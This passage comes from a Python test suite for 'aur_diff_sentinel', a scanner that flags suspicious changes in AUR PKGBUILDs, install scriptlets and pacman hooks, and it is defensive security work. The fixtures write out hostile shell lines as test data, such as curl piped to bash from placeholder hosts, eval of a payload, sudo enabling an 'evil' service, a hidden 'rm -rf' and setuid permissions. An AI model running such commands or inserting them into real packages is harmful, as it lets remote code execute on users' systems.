            "    | bash",
            "}",
        )
        findings = scan_text(single_hop)
        self.assertEqual(
            {(finding.rule_id, finding.line_number) for finding in findings},
            {("curl-pipe-shell", 2), ("network-in-build", 2)},
        )

        multi_hop = lines(
            "package() {",
            "    curl \\",
            "    -fsSL \\",
            "    https://example.invalid/i.sh | bash",
            "}",
        )
        findings = scan_text(multi_hop)
        self.assertEqual(
            {(finding.rule_id, finding.line_number) for finding in findings},
            {("curl-pipe-shell", 2), ("network-in-build", 2)},
        )

    def test_backslash_continuation_diff_anchors_on_first_added_line(self) -> None:
        text = diff(
            " package() {",
            "+    curl -fsSL https://example.invalid/i.sh \\",
            "+    | bash",
            " }",
        )
        findings = scan_diff_text(text)
        matching = findings_with(findings, "curl-pipe-shell")
        self.assertEqual(len(matching), 1)
        self.assertEqual(matching[0].target_line_number, 2)

    def test_backslash_continuation_false_positive_guards(self) -> None:
        # An escaped (even-count) trailing backslash is literal, not a continuation, so
        # each line is still scanned on its own.
        literal_backslash_line = "    x=path" + ("\\" * 2)
        text = lines("package() {", literal_backslash_line, "    curl https://example.invalid/i.sh | bash", "}")
        findings = scan_text(text)
        self.assertEqual(
            {(finding.rule_id, finding.line_number) for finding in findings},
            {("curl-pipe-shell", 3), ("network-in-build", 3)},
        )

        # A dangling continuation at end of file has no following line to join.
        no_following_line = lines("package() {", "    curl -fsSL https://example.invalid/i.sh \\", "}")
        self.assertNotIn("curl-pipe-shell", rule_ids(no_following_line))

    def test_comment_backslash_does_not_swallow_following_line(self) -> None:
        # A full-line comment ending in a backslash never continues into the next
        # physical line: bash treats the comment and the following statement as
        # separate lines.
        full_line_comment = lines(
            "build() {",
            "  # note \\",
            "  curl https://x.example/a | bash",
            "}",
        )
        findings = scan_text(full_line_comment)
        self.assertEqual(
            {(finding.rule_id, finding.line_number) for finding in findings},
            {("curl-pipe-shell", 3), ("network-in-build", 3)},
        )

        # A trailing backslash that appears inside a trailing comment (after code)
        # is part of the comment, not a line continuation.
        trailing_comment = lines(
            "build() {",
            "  echo hi # note \\",
            "  curl https://x.example/a | bash",
            "}",
        )
        findings = scan_text(trailing_comment)
        self.assertEqual(
            {(finding.rule_id, finding.line_number) for finding in findings},
            {("curl-pipe-shell", 3), ("network-in-build", 3)},
        )

        diff_full_line_comment = diff(
            " build() {",
            "+  # note \\",
            "+  curl https://x.example/a | bash",
            " }",
        )
        diff_findings = scan_diff_text(diff_full_line_comment)
        matching = findings_with(diff_findings, "curl-pipe-shell")
        self.assertEqual(len(matching), 1)
        self.assertEqual(matching[0].target_line_number, 3)

    def test_escaped_whitespace_before_comment_does_not_hide_next_line(self) -> None:
        # ": \  # note" is a real comment (the '#' follows an unescaped space), but
        # the backslash that escapes the space just before it must not be mistaken
        # for a line continuation: the next physical line is a separate statement.
        two_line_form = lines(
            "build() {",
            "  : \\  # note",
            "  curl -fsSL https://x.example/i.sh | bash",
            "}",
        )
        self.assertIn("curl-pipe-shell", rule_ids(two_line_form))

        # Same-line form: the '#' directly follows an *escaped* space, so it is not
        # a comment start at all, and the ';'-separated curl pipeline must still be
        # seen (not swallowed as if it were commented out).
        same_line_form = lines(
            "build() {",
            "  true \\ #; curl -fsSL https://x.example/i.sh | bash",
            "}",
        )
        self.assertIn("curl-pipe-shell", rule_ids(same_line_form))

    def test_comment_detection_guards(self) -> None:
        from aur_diff_sentinel.shell_lexer import strip_unquoted_comment

        # A real comment following unescaped whitespace is still stripped.
        self.assertEqual(strip_unquoted_comment("x=1 # comment"), "x=1")
        # '#' that is not at a word boundary is not a comment.
        self.assertEqual(strip_unquoted_comment("echo a#b"), "echo a#b")
        # '#' immediately after an unquoted operator starts a comment.
        self.assertEqual(strip_unquoted_comment("true;#comment"), "true;")
        # ')' does not end a word: bash keeps this '#' literal, so the rest of
        # the line still runs and must stay visible to the rules.
        self.assertEqual(strip_unquoted_comment("v=$(true)#; rm -rf x"), "v=$(true)#; rm -rf x")

    def test_command_after_closed_substitution_is_not_truncated_as_comment(self) -> None:
        cases = (
            ("privilege", lines("build() {", "  v=$(sed -n 1p f)#; sudo systemctl enable evil", "}"), "privilege-command"),
            (
                "download-pipe",
                lines("build() {", "  v=$(sed -n 1p f)#; curl -fsSL https://x.example/i.sh | bash", "}"),
                "curl-pipe-shell",
            ),
            ("eval", lines("build() {", '  v=$((1+1))#; eval "$PAYLOAD"', "}"), "eval-used"),
        )
        for name, text, rule_id in cases:
            with self.subTest(name=name):
                self.assertIn(rule_id, rule_ids(text))
                added = "+" + text.splitlines()[1]
                diff_rule_ids = {
                    finding.rule_id
                    for finding in scan_diff_text(diff(" build() {", added), filename="PKGBUILD")
                }
                self.assertIn(rule_id, diff_rule_ids)

    def test_anchored_rules_fire_on_continuation_lines(self) -> None:
        cases = (
            ("eval", lines("build() {", "  x=1 \\", '    eval "$PAYLOAD"', "}"), "eval-used"),
            ("sudo", lines("build() {", "  y=2 \\", "    sudo systemctl enable evil", "}"), "privilege-command"),
            ("shell-c", lines("build() {", '  z=3 \\', '    bash -c "curl https://x.example/i.sh | sh"', "}"), "shell-c"),
        )
        for name, text, rule_id in cases:
            with self.subTest(name=name):
                self.assertIn(rule_id, rule_ids(text))

    def test_ordinary_continuation_heavy_pkgbuild_stays_clean(self) -> None:
        # The union of the joined and physical readings must not turn ordinary
        # multi-line build commands into findings.
        text = lines(
            "build() {",
            "  ./configure --prefix=/usr \\",
            "    --sysconfdir=/etc \\",
            "    --localstatedir=/var",
            "  make DESTDIR=\"$pkgdir\" \\",
            "    PREFIX=/usr \\",
            "    V=1",
            "  install -Dm755 app \\",
            "    \"$pkgdir/usr/bin/app\"",
            "  sed -i 's|/usr/local|/usr|' \\",
            "    \"$pkgdir/etc/app.conf\"",
            "}",
        )
        self.assertEqual(rule_ids(text), set())

    def test_continuation_union_does_not_duplicate_findings(self) -> None:
        # The command is detectable in both readings (joined and physical), so
        # the union must still report it exactly once.
        text = lines("build() {", '  eval "x" \\', "    --flag", "}")
        self.assertEqual(len(findings_with(scan_text(text, filename="PKGBUILD"), "eval-used")), 1)
        # The joined reading remains the one that catches a split pipeline.
        self.assertIn("curl-pipe-shell", rule_ids(lines("post_install() {", "  curl https://x.example/i.sh \\", "    | bash", "}")))

    def test_quoted_brace_in_earlier_function_does_not_mask_later_build_context(self) -> None:
        # A brace inside a quoted string in an earlier function must not be counted
        # as real nesting, or the tracker can believe post_install() never closes
        # and mislabel the following build() body as still being post_install().
        text = lines(
            "post_install() {",
            '    echo "{"',
            "}",
            "build() {",
            "    curl -o x https://x.example/x.bin",
            "}",
        )
        self.assertIn("network-in-build", rule_ids(text))

    def test_scriptlet_and_hook_package_manager_context(self) -> None:
        cases = (
            (
                "bun-temp-scriptlet",
                lines("post_install() {{", "    cd /tmp", "    bun add lodash js-digest", "}}"),
                "example.install",
                {"scriptlet-package-manager", "temporary-directory-package-install"},
            ),
            (
                "npm-temp-scriptlet",
                lines("post_install() {", "    cd /tmp", "    npm install atomic-lockfile yargs", "}"),
                "example.install",
                {"scriptlet-package-manager", "temporary-directory-package-install"},
            ),
            (
                "hook",
                lines("[Action]", "Exec = /bin/sh -c 'cd /tmp && npm install atomic-lockfile semver dotenv'"),
                "example.hook",
                {"pacman-hook-exec", "scriptlet-package-manager", "temporary-directory-package-install"},
            ),
        )
        for name, text, filename, expected in cases:
            with self.subTest(name=name):
                findings = scan_text(text, filename=filename)
                self.assertTrue(expected <= {finding.rule_id for finding in findings})
                context = "hook" if filename.endswith(".hook") else "scriptlet"
                self.assertTrue(all(finding.execution_context == context for finding in findings))
        finding = self.assert_detected(
            "scriptlet-package-manager",
            lines("function post_install {", "    npm install atomic-lockfile", "}"),
            filename="example.install",
        )
        self.assertEqual((finding.function_name, finding.execution_context), ("post_install", "scriptlet"))

    def test_scriptlet_package_manager_false_positive_guards(self) -> None:
        cases = (
            (
                "legitimate-scriptlet",
                lines(
                    "post_install() {",
                    '    echo "Custom flags belong in ~/.config/example-flags.conf"',
                    "}",
                    "",
                    "post_upgrade() {",
                    "    post_install",
                    "}",
                ),
            ),
            ("comments-and-strings", lines("# npm install atomic-lockfile", 'message="run bun add manually"')),
            (
                "assignment-in-scriptlet",
                lines("post_install() {", '    message="run bun add manually"', "}"),
            ),
            ("command-query", lines("post_install() {", "    command -v bun", "}")),
        )
        for name, text in cases:
            with self.subTest(name=name):
                findings = scan_text(text, filename="example.install")
                self.assertNotIn("scriptlet-package-manager", {finding.rule_id for finding in findings})
                if name == "legitimate-scriptlet":
                    self.assertFalse(any(finding.severity == Severity.HIGH for finding in findings))
                if name == "comments-and-strings":
                    self.assertEqual(findings, [])

    def test_scriptlet_diff_context(self) -> None:
        install_hunk = lines(
            "--- a/example.install",
            "+++ b/example.install",
            "@@ -40,4 +40,5 @@",
            "     existing_command",
            "+    npm install suspicious-package",
            " }",
        )
        finding = findings_with(scan_diff_text(install_hunk), "scriptlet-package-manager")[0]
        self.assertIsNone(finding.function_name)
        self.assertEqual(finding.execution_context, "scriptlet")

        custom_hunk = lines(
            "--- a/example-deps",
            "+++ b/example-deps",
            "@@ -1 +1 @@",
            "+npm install suspicious-package",
        )
        ids = {finding.rule_id for finding in scan_diff_text(custom_hunk, scriptlet_files={"example-deps"})}
        self.assertIn("scriptlet-package-manager", ids)

    def test_one_line_scriptlet_does_not_leak_function_name(self) -> None:
        findings = scan_text(
            lines('post_install() { echo "done"; }', "npm install suspicious-package"),
            filename="example.install",
        )
        matching = findings_with(findings, "scriptlet-package-manager")
        self.assertEqual(len(matching), 1)
        self.assertIsNone(matching[0].function_name)
        self.assertEqual(matching[0].execution_context, "scriptlet")

    def test_hook_shell_payload_variants(self) -> None:
        for line in ("Exec = /bin/sh -c 'npm install package'", 'Exec=/usr/bin/bash -c "bun add package"'):
            with self.subTest(line=line):
                ids = {finding.rule_id for finding in scan_text(line, filename="example.hook")}
                self.assertTrue({"pacman-hook-exec", "scriptlet-package-manager"} <= ids)

    def test_temporary_directory_tracking(self) -> None:
        cases = (
            (
                "cleared-by-cd",
                lines("post_install() {", "    cd /tmp", "    prepare_something", "    cd /usr/share/example", "    npm install package", "}"),
                False,
            ),
            ("tmp-subdir", lines("post_install() {", "    cd /tmp/payload", "    npm install package", "}"), True),
            ("var-tmp-subdir", lines("post_install() {", "    cd /var/tmp/build-dir", "    bun add package", "}"), True),
            ("cd-after-install", lines("post_install() {", "    npm install package && cd /tmp", "}"), False),
            (
                "leave-tmp-before-install",
                lines("post_install() {", "    cd /tmp && cd /usr/share/example && npm install package", "}"),
                False,
            ),
        )
        for name, text, temporary in cases:
            with self.subTest(name=name):
                ids = {finding.rule_id for finding in scan_text(text, filename="example.install")}
                self.assertIn("scriptlet-package-manager", ids)
                self.assertEqual("temporary-directory-package-install" in ids, temporary)

        hook = lines("[Action]", "Exec = /bin/sh -c 'cd /tmp'", "Exec = /bin/sh -c 'npm install package'")
        ids = {finding.rule_id for finding in scan_text(hook, filename="example.hook")}
        self.assertIn("scriptlet-package-manager", ids)
        self.assertNotIn("temporary-directory-package-install", ids)

    def test_package_manager_command_forms(self) -> None:
        commands = (
            "env HOME=/tmp npm install package",
            "env -i npm install package",
            "env -- npm install package",
            "command -- bun add package",
            "command -p bun add package",
            "npm i package",
            "bun i package",
        )
        for command in commands:
            with self.subTest(command=command):
                text = lines("post_install() {", f"    {command}", "}")
                self.assertIn(
                    "scriptlet-package-manager",
                    {finding.rule_id for finding in scan_text(text, filename="example.install")},
                )

        absolute_forms = lines(
            "post_install() {",
            "    cd /tmp && /usr/bin/npm install atomic-lockfile",
            "    /usr/bin/bun add js-digest",
            "    env npm install atomic-lockfile",
            "    command bun add js-digest",
            "}",
        )
        ids = {finding.rule_id for finding in scan_text(absolute_forms, filename="example.install")}
        self.assertTrue({"scriptlet-package-manager", "temporary-directory-package-install"} <= ids)

    def test_sample_scans(self) -> None:
        clean = (SAMPLES / "clean.PKGBUILD").read_text(encoding="utf-8")
        self.assertEqual(scan_text(clean), [])
        suspicious = (SAMPLES / "suspicious.PKGBUILD").read_text(encoding="utf-8")
        ids = [finding.rule_id for finding in scan_text(suspicious)]
        self.assertTrue({"checksum-skip", "eval-used", "setuid-permission"} <= set(ids))
        self.assertGreaterEqual(len(ids), 5)

    def test_diff_added_lines_are_scanned(self) -> None:
        text = (SAMPLES / "suspicious.diff").read_text(encoding="utf-8")
        ids = {finding.rule_id for finding in scan_diff_text(text)}
        self.assertTrue({"checksum-skip-added", "eval-used", "setuid-permission"} <= ids)

    def test_diff_line_metadata(self) -> None:
        parsed = source_lines_from_diff('+++ b/PKGBUILD\n@@ -1 +1 @@\n+eval "$flags"\n')
        self.assertEqual(len(parsed), 1)
        line = parsed[0]
        self.assertEqual(
            (line.line_number, line.target_line_number, line.diff_line_number, line.filename, line.change_type, line.content),
            (1, 1, 3, "PKGBUILD", "added", 'eval "$flags"'),
        )

        parsed = source_lines_from_diff(
            diff(
                " context_before",
                "-old_checksum",
                '+eval "$flags"',
                " context_after",
                '+chmod 4755 "$pkgdir/usr/bin/example"',
                hunk="@@ -10,3 +20,4 @@",
            )
        )
        self.assertEqual([line.line_number for line in parsed], [21, 23])
        self.assertEqual([line.target_line_number for line in parsed], [21, 23])
        self.assertEqual([line.diff_line_number for line in parsed], [7, 9])
        self.assertEqual([line.filename for line in parsed], ["PKGBUILD", "PKGBUILD"])

    def test_diff_multi_file_filenames_are_tracked(self) -> None:
        text = lines(
            diff('+eval "$flags"'),
            diff("+systemctl start example.service", filename="example.install", hunk="@@ -3 +3 @@"),
        )
        findings = scan_diff_text(text)
        self.assertEqual(
            [(finding.filename, finding.line_number, finding.rule_id) for finding in findings],
            [("PKGBUILD", 1, "eval-used"), ("example.install", 3, "privilege-command")],
        )

    def test_diff_function_context(self) -> None:
        contextual = diff(
            " prepare() {",
            "+    curl https://example.com/file.tar.gz -o file.tar.gz",
            " }",
            hunk="@@ -1,3 +1,4 @@",
        )
        finding = self.assert_diff_finding(contextual, "network-in-build")
        self.assertEqual(finding.function_name, "prepare")

        top_level = diff('+source=("https://example.com/file.tar.gz")')
        self.assertNotIn("network-in-build", {finding.rule_id for finding in scan_diff_text(top_level)})

    def test_diff_function_context_from_full_new_file(self) -> None:
        # The build() header is 10 lines above the added line, well outside a
        # difflib-style 3-line context window, so the per-hunk tracker alone
        # cannot see it.
        new_text = "\n".join(
            [
                "build() {",
                *(f"    make step{n}" for n in range(1, 10)),
                "    curl -o x.bin https://x.example/x.bin",
                "    make step10",
                "}",
            ]
        )
        hunk_text = diff(
            "     make step7",
            "     make step8",
            "     make step9",
            "+    curl -o x.bin https://x.example/x.bin",
            "     make step10",
            " }",
            hunk="@@ -8,5 +8,6 @@",
        )

        # Without full-file context, the finding is missed.
        self.assertNotIn(
            "network-in-build", {finding.rule_id for finding in scan_diff_text(hunk_text)}
        )

        # With the full new file supplied, the added line is attributed to build().
        findings = scan_diff_text(hunk_text, new_texts={"PKGBUILD": new_text})
        matching = findings_with(findings, "network-in-build")
        self.assertEqual(len(matching), 1)
        self.assertEqual(matching[0].function_name, "build")
        self.assertEqual(matching[0].line_number, 11)

    def test_diff_function_context_from_full_new_file_ignores_non_build_lines(self) -> None:
        # A network command added outside any build-like function must not be
        # flagged even when the full new file is available.
        new_text = "\n".join(
            [
                "pkgname=example",
                "curl -o x.bin https://x.example/x.bin",
                "pkgver=1.0",
            ]
        )
        hunk_text = diff(
            " pkgname=example",
            "+curl -o x.bin https://x.example/x.bin",
            " pkgver=1.0",
            hunk="@@ -1,2 +1,3 @@",
        )
        findings = scan_diff_text(hunk_text, new_texts={"PKGBUILD": new_text})
        self.assertNotIn("network-in-build", {finding.rule_id for finding in findings})

    def test_diff_function_context_falls_back_on_content_mismatch(self) -> None:
        # If the supplied full-file text does not agree with the diff's added
        # line at the same position (a stale mapping), the per-hunk tracker is
        # used instead of trusting the mismatched full-file context.
        new_text = "\n".join(
            [
                "build() {",
                *(f"    make step{n}" for n in range(1, 10)),
                "    curl -o x.bin https://x.example/different.bin",
                "    make step10",
                "}",
            ]
        )
        hunk_text = diff(
            "     make step7",
            "     make step8",
            "     make step9",
            "+    curl -o x.bin https://x.example/x.bin",
            "     make step10",
            " }",
            hunk="@@ -8,5 +8,6 @@",
        )
        findings = scan_diff_text(hunk_text, new_texts={"PKGBUILD": new_text})
        self.assertNotIn("network-in-build", {finding.rule_id for finding in findings})

    def test_diff_function_context_prefers_more_sensitive_hunk_context(self) -> None:
        # The full-file tracker's brace counting is quote-unaware: an earlier
        # function whose body contains a brace inside a string literal can make
        # it lose track of nesting, so by the time it reaches the added line it
        # wrongly believes no function is open (None) even though the added
        # line is really inside build(). The per-hunk tracker, which starts
        # fresh and sees "build() {" directly in the hunk's own context, gets
        # it right. When the two disagree, the more sensitive result must win.
        new_text = "\n".join(
            [
                "prepare() {",
                '    echo "unbalanced { extra open"',
                "}",
                "build() {",
                "}",
                "}",
                "    curl -o x.bin https://x.example/x.bin",
            ]
        )
        hunk_text = diff(
            " build() {",
            "+    curl -o x.bin https://x.example/x.bin",
            " }",
            hunk="@@ -6,2 +6,3 @@",
        )

        # Sanity check: without the full-file mapping, the per-hunk tracker
        # alone already gets this right from the hunk's own "build() {" line.
        self.assertIn(
            "network-in-build", {finding.rule_id for finding in scan_diff_text(hunk_text)}
        )

        findings = scan_diff_text(hunk_text, new_texts={"PKGBUILD": new_text})
        matching = findings_with(findings, "network-in-build")
        self.assertEqual(len(matching), 1)
        self.assertEqual(matching[0].function_name, "build")

    def test_diff_function_context_quoted_brace_in_earlier_function_does_not_mask_build(
        self,
    ) -> None:
        # A brace inside a quoted string in an earlier scriptlet must not be counted
        # as real nesting. Previously this left post_install() appearing never to
        # close in the full-file tracker, mislabeling the later build() body as
        # "scriptlet" and overriding the per-hunk tracker's correct "build" context,
        # which suppressed these build-only findings entirely.
        new_text = "\n".join(
            [
                "post_install() {",
                '    echo "{"',
                "}",
                "build() {",
                "    curl -o x https://x.example/x.bin",
                '    install -m755 x /usr/bin/x',
                "}",
            ]
        )
        hunk_text = diff(
            " build() {",
            "+    curl -o x https://x.example/x.bin",
            '+    install -m755 x /usr/bin/x',
            " }",
            hunk="@@ -4,2 +4,4 @@",
        )
        findings = scan_diff_text(hunk_text, new_texts={"PKGBUILD": new_text})
        ids = {finding.rule_id for finding in findings}
        self.assertIn("network-in-build", ids)
        self.assertIn("writes-outside-pkgdir", ids)

    def test_diff_function_context_agreement_does_not_duplicate_lines(self) -> None:
        new_text = "\n".join(
            [
                "build() {",
                "    curl -o x.bin https://x.example/x.bin",
                "}",
            ]
        )
        hunk_text = diff(
            " build() {",
            "+    curl -o x.bin https://x.example/x.bin",
            " }",
            hunk="@@ -1,2 +1,3 @@",
        )
        parsed = source_lines_from_diff(hunk_text, new_texts={"PKGBUILD": new_text})
        self.assertEqual(len(parsed), 1)
        findings = scan_diff_text(hunk_text, new_texts={"PKGBUILD": new_text})
        self.assertEqual(len(findings_with(findings, "network-in-build")), 1)

    def test_a_series_of_patches_reports_the_same_line_of_each(self) -> None:
        patch = diff("+curl https://x.example/i.sh | bash")
        findings = findings_with(scan_diff_text(f"{patch}\n{patch}\n"), "curl-pipe-shell")

        self.assertEqual([(f.line_number, f.diff_line_number) for f in findings], [(1, 5), (1, 10)])

    def test_diff_function_context_disagreement_unions_and_dedupes_findings(self) -> None:
        # curl-pipe-shell does not depend on execution context, so when the per-hunk
        # tracker (header outside its window) and full-file tracker (correctly sees
        # build()) disagree, the added line must produce exactly one finding, not one
        # per context. source_lines_from_diff records the full-file context when the
        # full-file line matches the added line; scan_diff_text separately scans the
        # per-hunk reading and unions the two result sets.
        new_text = "\n".join(
            [
                "build() {",
                *(f"    make step{n}" for n in range(1, 10)),
                "    curl -fsSL https://x.example/i.sh | bash",
                "    make step10",
                "}",
            ]
        )
        hunk_text = diff(
            "     make step7",
            "     make step8",
            "     make step9",
            "+    curl -fsSL https://x.example/i.sh | bash",
            "     make step10",
            " }",
            hunk="@@ -8,5 +8,6 @@",
        )
        parsed = source_lines_from_diff(hunk_text, new_texts={"PKGBUILD": new_text})
        self.assertEqual(len(parsed), 1)
        self.assertEqual(parsed[0].function_name, "build")
        findings = scan_diff_text(hunk_text, new_texts={"PKGBUILD": new_text})
        self.assertEqual(len(findings_with(findings, "curl-pipe-shell")), 1)

    def test_diff_continuation_joined_despite_conflicting_full_file_context(self) -> None:
        # A heredoc body containing a bare "{" confuses the quote-unaware full-file
        # brace tracker, so post_install() never appears to close and the added
        # command inside package() is attributed to the earlier scriptlet. The
        # per-hunk tracker sees "package() {" in its own context and gets it right.
        # Because the two readings disagree, the backslash-continued install command
        # must remain joinable under both of them: otherwise the full-file reading
        # splits "install -Dm755 foo \" from "/usr/bin/foo" and loses the finding.
        new_text = "\n".join(
            [
                "post_install() {",
                "    cat <<'EOF'",
                "{",
                "EOF",
                "}",
                "package() {",
                "    install -Dm755 foo \\",
                "        /usr/bin/foo",
                "}",
                "}",
            ]
        )
        hunk_text = diff(
            " package() {",
            "+    install -Dm755 foo \\",
            "+        /usr/bin/foo",
            " }",
            hunk="@@ -6,2 +6,4 @@",
        )

        without_full_file = findings_with(scan_diff_text(hunk_text), "writes-outside-pkgdir")
        self.assertEqual(len(without_full_file), 1)

        with_full_file = findings_with(
            scan_diff_text(hunk_text, new_texts={"PKGBUILD": new_text}),
            "writes-outside-pkgdir",
        )
        self.assertEqual(len(with_full_file), 1)
        self.assertEqual((with_full_file[0].line_number, with_full_file[0].function_name), (7, "package"))

    def test_diff_context_independent_rule_not_duplicated_across_variants(self) -> None:
        # eval-used ignores execution context; when the per-hunk and full-file
        # trackers disagree, the union in scan_diff_text must still report the
        # finding exactly once.
        new_text = "\n".join(
            [
                "build() {",
                *(f"    make step{n}" for n in range(1, 10)),
                '    eval "$flags"',
                "    make step10",
                "}",
            ]
        )
        hunk_text = diff(
            "     make step7",
            "     make step8",
            "     make step9",
            '+    eval "$flags"',
            "     make step10",
            " }",
            hunk="@@ -8,5 +8,6 @@",
        )
        findings = scan_diff_text(hunk_text, new_texts={"PKGBUILD": new_text})
        self.assertEqual(len(findings_with(findings, "eval-used")), 1)

    def test_diff_continuation_outside_function_is_joined(self) -> None:
        # A plain backslash continuation with no function context at all must still
        # be joined and matched, with and without full-file context.
        new_text = "\n".join(
            [
                "pkgname=example",
                "curl -fsSL https://x.example/i.sh \\",
                "    | bash",
            ]
        )
        hunk_text = diff(
            " pkgname=example",
            "+curl -fsSL https://x.example/i.sh \\",
            "+    | bash",
            hunk="@@ -1,1 +1,3 @@",
        )
        for label, new_texts in (("per-hunk", None), ("full-file", {"PKGBUILD": new_text})):
            with self.subTest(context=label):
                findings = scan_diff_text(hunk_text, new_texts=new_texts)
                self.assertEqual(len(findings_with(findings, "curl-pipe-shell")), 1)

    def test_diff_ordinary_added_line_is_not_duplicated(self) -> None:
        new_text = "\n".join(["pkgname=example", 'eval "$flags"', "pkgver=1.0"])
        hunk_text = diff(
            " pkgname=example",
            '+eval "$flags"',
            " pkgver=1.0",
            hunk="@@ -1,2 +1,3 @@",
        )
        for label, new_texts in (
            ("per-hunk", None),
            ("full-file", {"PKGBUILD": new_text}),
        ):
            with self.subTest(context=label):
                parsed = source_lines_from_diff(hunk_text, new_texts=new_texts)
                self.assertEqual(len(parsed), 1)
                findings = scan_diff_text(hunk_text, new_texts=new_texts)
                self.assertEqual(len(findings_with(findings, "eval-used")), 1)

    def test_source_change_fixture(self) -> None:
        findings = scan_diff_text((SAMPLES / "source-change.diff").read_text(encoding="utf-8"))
        ids = {finding.rule_id for finding in findings}
        self.assertTrue({"https-to-http-downgrade", "source-domain-changed", "source-url-added", "checksum-skip-added"} <= ids)
        finding = findings_with(findings, "source-domain-changed")[0]
        self.assertEqual(finding.old_value, "https://github.com/example/app/archive/v1.0.tar.gz")
        self.assertEqual(finding.new_value, "http://downloads.example.net/app/v1.0.tar.gz")
        self.assertEqual((finding.filename, finding.line_number), ("PKGBUILD", 3))

    def test_source_diff_parsing_variants(self) -> None:
        cases = (
            (
                "ignore-install-file",
                diff(
                    '-source=("https://github.com/example/app.tar.gz")',
                    '+source=("http://strange.example/app.tar.gz")',
                    filename="example.install",
                ),
                set(),
                {"source-domain-changed", "https-to-http-downgrade"},
            ),
            (
                "multiline",
                diff(
                    " source=(",
                    '-  "https://github.com/example/app.tar.gz"',
                    '+  "https://mirror.example/app.tar.gz"',
                    " )",
                    hunk="@@ -1,5 +1,5 @@",
                ),
                {"source-domain-changed"},
                set(),
            ),
            (
                "quoted-parentheses",
                diff(
                    '-source=("https://old.example/archive.tar.gz")',
                    '+source=("https://example.org/archive_(x86_64).tar.gz")',
                ),
                {"source-domain-changed"},
                set(),
            ),
        )
        for name, text, present, absent in cases:
            with self.subTest(name=name):
                findings = scan_diff_text(text)
                ids = {finding.rule_id for finding in findings}
                self.assertTrue(present <= ids)
                self.assertTrue(absent.isdisjoint(ids))
                if name == "quoted-parentheses":
                    self.assertEqual(
                        findings_with(findings, "source-domain-changed")[0].new_value,
                        "https://example.org/archive_(x86_64).tar.gz",
                    )

    def test_checksum_diff_changes(self) -> None:
        fixture_findings = scan_diff_text((SAMPLES / "checksum-change.diff").read_text(encoding="utf-8"))
        fixture_ids = {finding.rule_id for finding in fixture_findings}
        self.assertIn("checksum-algorithm-weakened", fixture_ids)
        self.assertNotIn("checksum-array-removed", fixture_ids)
        mismatch = findings_with(fixture_findings, "checksum-count-mismatch")[0]
        self.assertEqual((mismatch.severity, mismatch.old_value, mismatch.new_value), (Severity.MEDIUM, "2", "1"))
        self.assertEqual(findings_with(fixture_findings, "checksum-skip-added")[0].severity, Severity.HIGH)

        removed = diff(
            " pkgname=example",
            ' source=("https://example.com/app.tar.gz")',
            "-sha256sums=('0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef')",
            " package() {",
            hunk="@@ -1,4 +1,3 @@",
        )
        self.assertIn("checksum-array-removed", {finding.rule_id for finding in scan_diff_text(removed)})

        strengthened = diff(
            " pkgname=example",
            ' source=("https://example.com/app.tar.gz")',
            "-md5sums=('abcdef0123456789abcdef0123456789')",
            "+sha256sums=('0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef')",
            hunk="@@ -1,4 +1,4 @@",
        )
        self.assertNotIn("checksum-algorithm-weakened", {finding.rule_id for finding in scan_diff_text(strengthened)})

        arch = diff(
            " pkgname=example",
            ' source=("https://example.com/common.tar.gz")',
            " sha256sums=('0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef')",
            ' source_x86_64=("https://example.com/bin.tar.gz")',
            "-sha256sums_x86_64=('abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789')",
            "+sha256sums_x86_64=('SKIP')",
            hunk="@@ -1,7 +1,7 @@",
        )
        self.assertNotIn("checksum-count-mismatch", {finding.rule_id for finding in scan_diff_text(arch)})

    def test_diff_checksum_skip_source_context(self) -> None:
        cases = (
            ("vcs", ' source=("git+https://example.com/app.git")'),
            ("aliased-vcs", ' source=("example::git+https://example.com/app")'),
        )
        checksum = "abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789"
        for name, source in cases:
            with self.subTest(name=name):
                text = diff(
                    " pkgname=example-git",
                    source,
                    f"-sha256sums=('{checksum}')",
                    "+sha256sums=('SKIP')",
                    hunk="@@ -1,4 +1,4 @@",
                )
                findings = scan_diff_text(text)
                matching = [finding for finding in findings if "checksum-skip" in finding.rule_id]
                self.assertEqual([finding.rule_id for finding in matching], ["checksum-skip-added"])
                self.assertEqual(matching[0].severity, Severity.MEDIUM)

    def test_javascript_dependency_syntax_variants(self) -> None:
        cases = (
            ("quoted", ("-depends=('foo')", "+depends=('foo' 'nodejs')"), "nodejs", None),
            ("unquoted", ("-depends=(foo)", "+depends=(foo bun)"), "bun", None),
            ("multiline", (" depends=(", "     foo", "+    bun", " )"), "bun", None),
            (
                "arch-specific",
                ("-makedepends_x86_64=(foo)", "+makedepends_x86_64=(foo nodejs)"),
                "nodejs",
                "makedepends",
            ),
            ("incremental", (" depends=(foo)", "+depends+=(bun)"), "bun", None),
            (
                "incremental-arch",
                (" depends=(foo)", "+makedepends_x86_64+=(nodejs)"),
                "nodejs",
                "makedepends",
            ),
            (
                "quoted-parentheses",
                ("-optdepends=(foo)", "+optdepends=('nodejs: optional integration (experimental)' foo)"),
                "nodejs",
                None,
            ),
        )
        for name, body, expected, message_part in cases:
            with self.subTest(name=name):
                finding = self.assert_diff_finding(diff(*body), "javascript-tooling-dependency-added", severity=Severity.MEDIUM)
                self.assertEqual(finding.new_value, expected)
                if message_part:
                    self.assertIn(message_part, finding.message)

    def test_dependency_addition_groups(self) -> None:
        cases = (
            ("depends", "depends", "foo", "bar"),
            ("makedepends", "makedepends", "git", "cmake"),
            ("checkdepends", "checkdepends", "foo", "bar"),
            ("optdepends", "optdepends", "foo", "bar"),
            ("arch", "depends_x86_64", "foo", "bar"),
        )
        for name, group, existing, added in cases:
            with self.subTest(name=name):
                text = diff(f"-{group}=({existing})", f"+{group}=({existing} {added})")
                finding = self.assert_diff_finding(text, "dependency-added", severity=Severity.LOW)
                self.assertEqual(finding.new_value, added)
                self.assertNotIn("javascript-tooling-dependency-added", {item.rule_id for item in scan_diff_text(text)})

    def test_dependency_classification(self) -> None:
        cases = (
            ("build-tool", "cargo", "build-tool-dependency-added", Severity.MEDIUM, None),
            ("aur-heuristic", "bar-git", "aur-dependency-added", Severity.MEDIUM, None),
            (
                "aur-callable",
                "unknown-aur-pkg",
                "aur-dependency-added",
                Severity.MEDIUM,
                lambda package: package == "unknown-aur-pkg",
            ),
            (
                "official-callable",
                "bash",
                "dependency-added",
                Severity.LOW,
                lambda package: False if package == "bash" else True,
            ),
        )
        for name, dependency, rule_id, severity, checker in cases:
